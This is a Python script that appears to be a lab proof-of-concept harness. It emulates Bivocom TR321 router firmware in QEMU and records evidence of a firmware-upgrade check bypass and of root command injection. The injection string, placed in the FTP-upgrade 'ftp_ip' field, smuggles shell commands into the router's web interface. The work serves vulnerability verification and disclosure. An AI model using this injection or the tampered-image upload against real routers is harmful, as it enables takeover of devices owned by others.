#!/usr/bin/env python3
"""B06-15 Bivocom TR321 (TR321-B, MT7628, OpenWrt 15.05) - full-system PoC run.

Boots the vendor root filesystem (unmodified vendor files, vendor /sbin/init as PID 1) as a ram disk in
qemu-system-mipsel (Malta, Debian kernel 4.19) and drives the real HTTP interface from the host:

  [1] CLI   sysupgrade -T on the vendor image and on forged/truncated/renamed images (guest transcript)
  [2] Web   LuCI login -> upload control image (rejected) -> upload tampered image (accepted) ->
            step 2 (/sbin/sysupgrade ... mtd write /tmp/firmware.img Firmware, recorded by a logging shim)
  [3] Web   FTP-upgrade form field ftp_ip with a shell metacharacter -> command runs as root (uhttpd user)

Lab-only changes inside the emulated ram disk (never in the firmware file):
  * sbin/mtd      -> poc/lab/mtd_shim.sh (logs argv, then execs the vendor binary kept at /lab/mtd.real)
  * etc/shadow    -> the `admin` account gets a known password (vendor hash is an unknown MD5-crypt value)
  * /lab/*        -> transcript scripts, the test images and the two network driver modules

usage: emu_run.py --rootfs <extracted TR321-B rootfs> --img-dir <dir with vendor|tampered|truncated|renamed.img>
                  --out <evidence dir> --work <scratch dir for the ram disk image>
Run with ~/.conda/envs/iotverify/bin/python (python 3.11: needs the `crypt` module).
"""
import argparse
import crypt
import datetime
import gzip
import hashlib
import json
import os
import re
import shlex
import shutil
import signal
import socket
import stat
import subprocess as sp
import sys
import time
from pathlib import Path

PW = 'LabPass1'                                   # lab password for the `admin` account (ram disk copy only)
INJECT = ("127.0.0.1; id > /tmp/pwned; grep -E '^(Name|PPid|Uid|Gid):' /proc/$$/status >> /tmp/pwned; #")
HERE = Path(__file__).resolve().parent


def now():
    return datetime.datetime.now().astimezone().isoformat(timespec='seconds')


def sha(path):
    return hashlib.sha256(Path(path).read_bytes()).hexdigest()


def build_initramfs(root, img_dir, work, out):
    sys.path.insert(0, str(Path.home() / 'IotAgentQemu'))
    from experiments.mvp_guardrailed_harness.vm_substrate import _CpioEntry, _NewcWriter
    root = Path(root)
    shadow = (root / 'etc/shadow').read_text()
    lines = shadow.splitlines(True)
    hit = 0
    for i, line in enumerate(lines):
        if line.startswith('admin:'):
            fields = line.split(':')
            fields[1] = crypt.crypt(PW, '$1$lbsltB06')
            lines[i] = ':'.join(fields)
            hit += 1
    assert hit == 1, hit
    lab_shadow = ''.join(lines).encode()
    initrd = Path(work) / 'lab-initrd.cpio.gz'
    record = {'vendor_sbin_mtd_sha256': sha(root / 'sbin/mtd')}
    with open(initrd, 'wb') as fp, gzip.GzipFile(filename='', mode='wb', compresslevel=2, mtime=0, fileobj=fp) as gz:
        cw = _NewcWriter(gz)
        cw.add(_CpioEntry('.', stat.S_IFDIR | 0o755), parents=False)
        replaced = {'sbin/mtd', 'etc/shadow'}
        for f in sorted(root.rglob('*')):
            rel = f.relative_to(root).as_posix()
            if rel in replaced:
                continue
            mode = f.lstat().st_mode
            if stat.S_ISLNK(mode):
                data = os.fsencode(os.readlink(f))
            elif stat.S_ISREG(mode):
                data = f.read_bytes()
            elif stat.S_ISDIR(mode):
                data = b''
            else:
                raise ValueError(f)
            cw.add(_CpioEntry(rel, mode, data))
        cw.add(_CpioEntry('sbin/mtd', stat.S_IFREG | 0o755, (HERE / 'lab/mtd_shim.sh').read_bytes()))
        cw.add(_CpioEntry('etc/shadow', stat.S_IFREG | 0o600, lab_shadow))
        for name, major, minor in [('console', 5, 1), ('null', 1, 3), ('ttyS0', 4, 64), ('ttyS1', 4, 65)]:
            cw.add(_CpioEntry('dev/' + name, stat.S_IFCHR | 0o600, rdev=os.makedev(major, minor)))
        cw.add(_CpioEntry('lab/mtd.real', stat.S_IFREG | 0o755, (root / 'sbin/mtd').read_bytes()))
        cw.add(_CpioEntry('lab/start', stat.S_IFREG | 0o755, (HERE / 'lab/start.sh').read_bytes()))
        cw.add(_CpioEntry('lab/poc.sh', stat.S_IFREG | 0o755, (HERE / 'lab/poc.sh').read_bytes()))
        mods = Path.home() / 'datasets/kernels/malta_419_modules'
        for name in ('mii.ko', 'pcnet32.ko'):
            cw.add(_CpioEntry('lab/' + name, stat.S_IFREG | 0o644, (mods / name).read_bytes()))
        for name in ('vendor', 'tampered', 'truncated', 'renamed'):
            cw.add(_CpioEntry('lab/img/%s.img' % name, stat.S_IFREG | 0o644, (Path(img_dir) / (name + '.img')).read_bytes()))
        cw.finish()
    record['admin_hash_in_ram_disk'] = [l.split(':')[1] for l in lab_shadow.decode().splitlines() if l.startswith('admin:')][0]
    return initrd, record


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--rootfs', required=True)
    ap.add_argument('--img-dir', required=True)
    ap.add_argument('--out', required=True)
    ap.add_argument('--work', required=True)
    ap.add_argument('--max-seconds', type=int, default=240)
    a = ap.parse_args()
    out, work = Path(a.out), Path(a.work)
    out.mkdir(parents=True, exist_ok=True)
    work.mkdir(parents=True, exist_ok=True)
    initrd, record = build_initramfs(a.rootfs, a.img_dir, work, out)
    kernel = Path.home() / 'datasets/kernels/vmlinux-4.19.0-21-4kc-malta'
    with socket.socket() as s:
        s.bind(('127.0.0.1', 0))
        port = s.getsockname()[1]
    tty, con = out / 'transcript_ttyS1.log', out / 'console_ttyS0.log'
    for f in (tty, con):                 # QEMU only opens them on first output
        f.write_bytes(b'')
    cmd = ['qemu-system-mipsel', '-name', 'B06-15-poc', '-no-user-config', '-M', 'malta', '-cpu', '24Kf',
           '-accel', 'tcg', '-m', '384',
           '-kernel', str(kernel), '-initrd', str(initrd),
           '-append', 'console=ttyS0,115200 rdinit=/lab/start rootfstype=ramfs panic=0 loglevel=7',
           '-display', 'none', '-monitor', 'none', '-serial', 'file:' + str(con), '-serial', 'file:' + str(tty),
           '-no-reboot',
           '-nic', 'user,model=pcnet,restrict=on,net=192.168.1.0/24,host=192.168.1.2,'
                   'hostfwd=tcp:127.0.0.1:%d-192.168.1.1:80' % port]
    (out / 'qemu.cmd').write_text(shlex.join(cmd) + '\n')
    meta = {'firmware': 'Bivocom TR321-B Bivocom321-B1-21.1.0.22.img', 'start': now(), 'qemu': shlex.join(cmd),
            'host_port': port, 'guest': 'http://192.168.1.1 (hostfwd 127.0.0.1:%d)' % port,
            'lab_changes': ['sbin/mtd -> poc/lab/mtd_shim.sh (vendor binary at /lab/mtd.real, sha256 %s)' % record['vendor_sbin_mtd_sha256'],
                            'etc/shadow admin hash -> lab value (vendor value is an unknown MD5-crypt hash)',
                            '/lab scripts, test images, mii.ko/pcnet32.ko'],
            'images_sha256': {n: sha(Path(a.img_dir) / (n + '.img')) for n in ('vendor', 'tampered', 'truncated', 'renamed')},
            'admin_hash_in_ram_disk': record['admin_hash_in_ram_disk'],
            'http': []}

    def save():
        (out / 'run.json').write_text(json.dumps(meta, indent=2) + '\n')

    def interrupt(signum, _frame):
        raise SystemExit(128 + signum)

    for sig in (signal.SIGHUP, signal.SIGTERM):
        signal.signal(sig, interrupt)
    jar = str(work / 'cookies.txt')
    base = 'http://127.0.0.1:%d' % port

    def http(name, args, timeout=90):
        full = ['curl', '-q', '--noproxy', '*', '-sS', '--http1.1', '-i', '--max-time', str(timeout)] + args
        with open(out / (name + '.body'), 'wb') as body, open(out / (name + '.stderr'), 'wb') as err:
            c = sp.run(full, stdout=body, stderr=err, timeout=timeout + 5)
        data = (out / (name + '.body')).read_bytes()
        head, _, payload = data.partition(b'\r\n\r\n')
        rec = {'step': name, 'time': now(), 'cmd': shlex.join(full), 'curl_exit': c.returncode,
               'status': head.split(b'\r\n')[0].decode('latin1')[:120] if head else '', 'bytes': len(data)}
        meta['http'].append(rec)
        save()
        print(name, rec['status'], rec['bytes'], flush=True)
        return data, rec

    def wait_marker(markers, limit):
        t0 = time.monotonic()
        while time.monotonic() - t0 < limit:
            if p.poll() is not None:
                return 'qemu exited'
            raw = con.read_bytes() + tty.read_bytes()
            for m in markers:
                if isinstance(m, bytes) and m in raw:
                    return m.decode()
            if b'Kernel panic' in con.read_bytes():
                return 'kernel panic'
            time.sleep(0.5)
        return 'timeout'

    def redact(data):
        return re.sub(rb'(;stok=)[0-9a-f]{8,}', rb'\1<token>', data)

    stop = 'observation timeout'
    with open(out / 'qemu.stderr', 'wb') as log:
        p = sp.Popen(cmd, stdin=sp.DEVNULL, stdout=log, stderr=log)
        meta['qemu_pid'] = p.pid
        save()
        print('qemu pid', p.pid, 'port', port, now(), flush=True)
        t0 = time.monotonic()
        try:
            r = wait_marker([b'@@NET_READY', b'@@PWNED /tmp/pwned was not created'], 150)
            meta['net_ready'] = {'after_s': round(time.monotonic() - t0, 2), 'result': r}
            if r == '@@NET_READY':
                time.sleep(3)
                try:
                    # ------------------------------------------------------------------ [2] login
                    # precondition: no session -> LuCI renders its login form, the upload is discarded
                    http('00_unauth_get', [base + '/cgi-bin/luci/admin/administrate/router_upgrade'])
                    http('00_unauth_upload', ['-F', 'image=@%s/tampered.img' % a.img_dir,
                                              base + '/cgi-bin/luci/admin/administrate/router_upgrade'])
                    d, _ = http('01_login', ['-c', jar, '-b', jar, '--data-urlencode', 'username=admin',
                                            '--data-urlencode', 'password=' + PW, base + '/cgi-bin/luci'])
                    m = re.search(rb'(;stok=)([0-9a-fA-F]{8,})', d)
                    if not m:
                        d2, _ = http('02_after_login', ['-b', jar, base + '/cgi-bin/luci/admin/administrate/router_upgrade'])
                        m = re.search(rb'(;stok=)([0-9a-fA-F]{8,})', d2)
                    if m:
                        stok = m.group(2).decode()
                        meta['luci_login'] = 'ok (session cookie sysauth + URL token)'
                        url_up = base + '/cgi-bin/luci/;stok=%s/admin/administrate/router_upgrade' % stok
                        url_ftp = base + '/cgi-bin/luci/;stok=%s/admin/administrate/ftp_upgrade' % stok
                        http('03_upgrade_page', ['-b', jar, url_up])
                        # ------------------------------------------------------------- control image
                        http('04_upload_renamed_control', ['-b', jar, '-F', 'image=@%s/renamed.img' % a.img_dir, url_up])
                        # ------------------------------------------------------------- tampered image
                        http('05_upload_tampered', ['-b', jar, '-F', 'image=@%s/tampered.img' % a.img_dir, url_up])
                        # ------------------------------------------------------------- truncated image
                        http('06_upload_truncated', ['-b', jar, '-F', 'image=@%s/truncated.img' % a.img_dir, url_up])
                        # ------------------------------------------------------------- [3] command injection
                        http('07_ftp_inject', ['-b', jar, '--data-urlencode', 'save_config=2', '--data-urlencode', 'ftp_flash=2',
                                              '--data-urlencode', 'ftp_ip=' + INJECT, '--data-urlencode', 'ftp_port=21',
                                              '--data-urlencode', 'ftp_path=/x.img', '--data-urlencode', 'ftp_username=a',
                                              '--data-urlencode', 'ftp_password=b', url_ftp])
                        r2 = wait_marker([b'@@PWNED_CONTENT_END', b'@@PWNED /tmp/pwned was not created'], 90)
                        meta['inject_wait'] = r2
                        # ------------------------------------------------------------- [2] step 2: flash
                        http('08_reupload_tampered', ['-b', jar, '-F', 'image=@%s/tampered.img' % a.img_dir, url_up])
                        tampered = (Path(a.img_dir) / 'tampered.img').read_bytes()
                        meta['tampered_img_md5'] = hashlib.md5(tampered).hexdigest()
                        meta['tampered_img_size'] = len(tampered)
                        time.sleep(8)          # let the guest watcher hash the stored /tmp/firmware.img
                        http('09_step2_flash', ['-b', jar, '-d', 'step=2', '-d', 'keep=1', url_up], timeout=60)
                        stop = wait_marker([b'@@MTD_SHIM vendor mtd'], 150)
                        # vendor platform_do_upgrade continues with "reboot": wait for it (QEMU exits on -no-reboot)
                        meta['after_shim'] = wait_marker([b'reboot: Restarting system'], 90)
                    else:
                        meta['luci_login'] = 'no URL token in response'
                except (sp.TimeoutExpired, OSError) as e:
                    meta['http_error'] = repr(e)
            else:
                meta['luci_login'] = 'skipped: ' + r
            stop = stop if stop != 'observation timeout' else wait_marker([b'@@MTD_SHIM vendor mtd'], 5)
        finally:
            if p.poll() is None:
                p.terminate()
                try:
                    p.wait(10)
                except sp.TimeoutExpired:
                    p.kill()
                    p.wait()
            meta.update(end=now(), qemu_exit=p.returncode, elapsed_s=round(time.monotonic() - t0, 2))
            meta['stop_reason'] = stop
            save()
    # redact the session token in the stored HTTP transcripts (keep the headers otherwise verbatim)
    for f in out.glob('*.body'):
        f.write_bytes(redact(f.read_bytes()))
    print('stop:', stop, 'qemu exit', p.returncode, now(), flush=True)
    return 0


if __name__ == '__main__':
    sys.exit(main())
